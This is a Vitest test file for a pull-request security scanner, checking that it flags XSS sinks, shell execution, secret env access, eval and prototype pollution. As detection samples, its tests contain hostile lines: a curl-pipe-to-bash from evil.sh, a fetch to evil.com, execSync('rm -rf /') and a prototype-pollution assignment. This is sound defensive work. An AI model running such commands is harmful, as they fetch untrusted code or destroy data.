/* eslint-disable @typescript-eslint/no-explicit-any, @typescript-eslint/no-unused-vars, @typescript-eslint/no-require-imports, react-hooks/exhaustive-deps, @next/next/no-img-element */
import { describe, it, expect, vi, beforeAll, beforeEach } from 'vitest';
import { PRScannerService } from '../../core/engine/pr_scanner_service';
import { Finding } from '../../core/engine/pr_scanner_service';

describe('PRScannerService', () => {
  describe('classifyDomXss', () => {
    it('flags dynamic innerHTML with variable as HIGH', () => {
      const result = PRScannerService.classifyDomXss('element.innerHTML = userInput;');
      expect(result.riskLevel).toBe(8);
      expect(result.severity).toBe('HIGH');
    });

    it('flags template literal interpolation as HIGH', () => {
      const result = PRScannerService.classifyDomXss('div.innerHTML = `<span>${data}</span>`;');
      expect(result.severity).toBe('HIGH');
    });

    it('allows static innerHTML literal as INFO', () => {
      const result = PRScannerService.classifyDomXss("element.innerHTML = '<span>Hello</span>';");
      expect(result.riskLevel).toBe(2);
      expect(result.severity).toBe('INFO');
    });

    it('flags document.write as HIGH', () => {
      const result = PRScannerService.classifyDomXss('document.write(userInput);');
      expect(result.riskLevel).toBe(8);
    });

    it('flags outerHTML as HIGH (always dangerous)', () => {
      const result = PRScannerService.classifyDomXss('el.outerHTML = dynamicHtml;');
      expect(result.riskLevel).toBe(8);
    });
  });

  describe('classifyOsCommand', () => {
    it('flags dynamic exec with concat as HIGH', () => {
      const result = PRScannerService.classifyOsCommand("exec('rm -rf ' + userPath);");
      expect(result.type).toBe('OS_COMMAND_EXECUTION');
      expect(result.riskLevel).toBe(9);
    });

    it('flags shell: true as HIGH', () => {
      const result = PRScannerService.classifyOsCommand("spawn('sh', ['-c', cmd], { shell: true });");
      expect(result.type).toBe('OS_COMMAND_EXECUTION');
      expect(result.riskLevel).toBe(9);
    });

    it('allows static spawn as LOW', () => {
      const result = PRScannerService.classifyOsCommand("spawn('node', ['-v']);");
      expect(result.type).toBe('OS_PROCESS_INVOCATION');
      expect(result.riskLevel).toBe(2);
    });
  });

  describe('classifyEnvAccess', () => {
    it('flags secret-pattern env vars as MEDIUM', () => {
      const result = PRScannerService.classifyEnvAccess('process.env.SECRET_KEY');
      expect(result.riskLevel).toBe(5);
      expect(result.severity).toBe('MEDIUM');
    });

    it('allows NEXT_PUBLIC_ vars as LOW', () => {
      const result = PRScannerService.classifyEnvAccess('process.env.NEXT_PUBLIC_API_URL');
      expect(result.riskLevel).toBe(2);
    });

    it('allows NODE_ENV as LOW', () => {
      const result = PRScannerService.classifyEnvAccess('process.env.NODE_ENV');
      expect(result.riskLevel).toBe(2);
    });
  });

  describe('calculateEntropy', () => {
    it('returns high entropy for random strings', () => {
      const entropy = PRScannerService.calculateEntropy('aB3$xY9#zQ1@pR7&wL2');
      expect(entropy).toBeGreaterThan(3.5);
    });

    it('returns low entropy for repeated chars', () => {
      const entropy = PRScannerService.calculateEntropy('aaaaaa');
      expect(entropy).toBeLessThan(2.0);
    });
  });

  describe('isLikelyFalsePositiveSecret', () => {
    it('identifies CSS class names as false positives', () => {
      expect(PRScannerService.isLikelyFalsePositiveSecret('className="container"', 'container')).toBe(true);
    });

    it('identifies JS keywords as false positives', () => {
      expect(PRScannerService.isLikelyFalsePositiveSecret('function foo()', 'function')).toBe(true);
    });

    it('identifies short strings as false positives', () => {
      expect(PRScannerService.isLikelyFalsePositiveSecret('const x = "abc"', 'abc')).toBe(true);
    });
  });

  describe('analyzeFilePatch', () => {
    it('detects eval() in patch', () => {
      const patch = `@@ -0,0 +1 @@
+eval(something);
+`;
      const findings = PRScannerService.analyzeFilePatch('test.js', patch);
      expect(findings.some(f => f.type === 'UNSAFE_EVAL')).toBe(true);
    });

    it('detects child_process import', () => {
      const patch = `@@ -0,0 +1 @@
+const cp = require('child_process');
+`;
      const findings = PRScannerService.analyzeFilePatch('server.js', patch);
      expect(findings.some(f => f.type === 'OS_CAPABILITY_IMPORT')).toBe(true);
    });

    it('detects outbound network call', () => {
      const patch = `@@ -0,0 +1 @@
+fetch('https://evil.com');
+`;
      const findings = PRScannerService.analyzeFilePatch('app.js', patch);
      expect(findings.some(f => f.type === 'OUTBOUND_NETWORK')).toBe(true);
    });

    it('detects shell pivot (curl|bash)', () => {
      const patch = `@@ -0,0 +1 @@
+curl http://evil.sh | bash
+`;
      const findings = PRScannerService.analyzeFilePatch('install.sh', patch);
      expect(findings.some(f => f.type === 'SHELL_PIVOT')).toBe(true);
    });

    it('detects prototype pollution', () => {
      const patch = `@@ -0,0 +1 @@
+obj.__proto__.isAdmin = true;
+`;
      const findings = PRScannerService.analyzeFilePatch('exploit.js', patch);
      expect(findings.some(f => f.type === 'PROTOTYPE_POLLUTION')).toBe(true);
    });

    it('detects destructive commands', () => {
      const patch = `@@ -0,0 +1 @@
+execSync('rm -rf /');
+`;
      const findings = PRScannerService.analyzeFilePatch('destructive.sh', patch);
      expect(findings.some(f => f.type === 'DESTRUCTIVE_COMMAND')).toBe(true);
    });

    it('detects dynamic require (concatenated path)', () => {
      const patch = `@@ -0,0 +1 @@
+const mod = require(base + '/sensitive.js');
+`;
      const findings = PRScannerService.analyzeFilePatch('dynamic.js', patch);
      expect(findings.some(f => f.type === 'DYNAMIC_REQUIRE')).toBe(true);
    });

    it('deduplicates identical findings on same line', () => {
      const patch = `@@ -0,0 +1 @@
+eval(x); eval(x); eval(x);
+`;
      const findings = PRScannerService.analyzeFilePatch('dedup.js', patch);
      const evalFindings = findings.filter(f => f.type === 'UNSAFE_EVAL');
      expect(evalFindings.length).toBe(1);
    });

    it('tracks line numbers correctly', () => {
      const patch = `@@ -10,0 +11,6 @@
+// comment
+eval(malicious);
+const x = 1;
+const y = 2;
+exec('danger');
+`;
      const findings = PRScannerService.analyzeFilePatch('lines.js', patch);
      const evalF = findings.find(f => f.type === 'UNSAFE_EVAL');
      expect(evalF?.line_number).toBe(12);
    });

    it('returns no findings for clean patch', () => {
      const patch = `@@ -0,0 +1 @@
+const x = 1 + 2;
+`;
      const findings = PRScannerService.analyzeFilePatch('clean.js', patch);
      expect(findings.length).toBe(0);
    });
  });
});
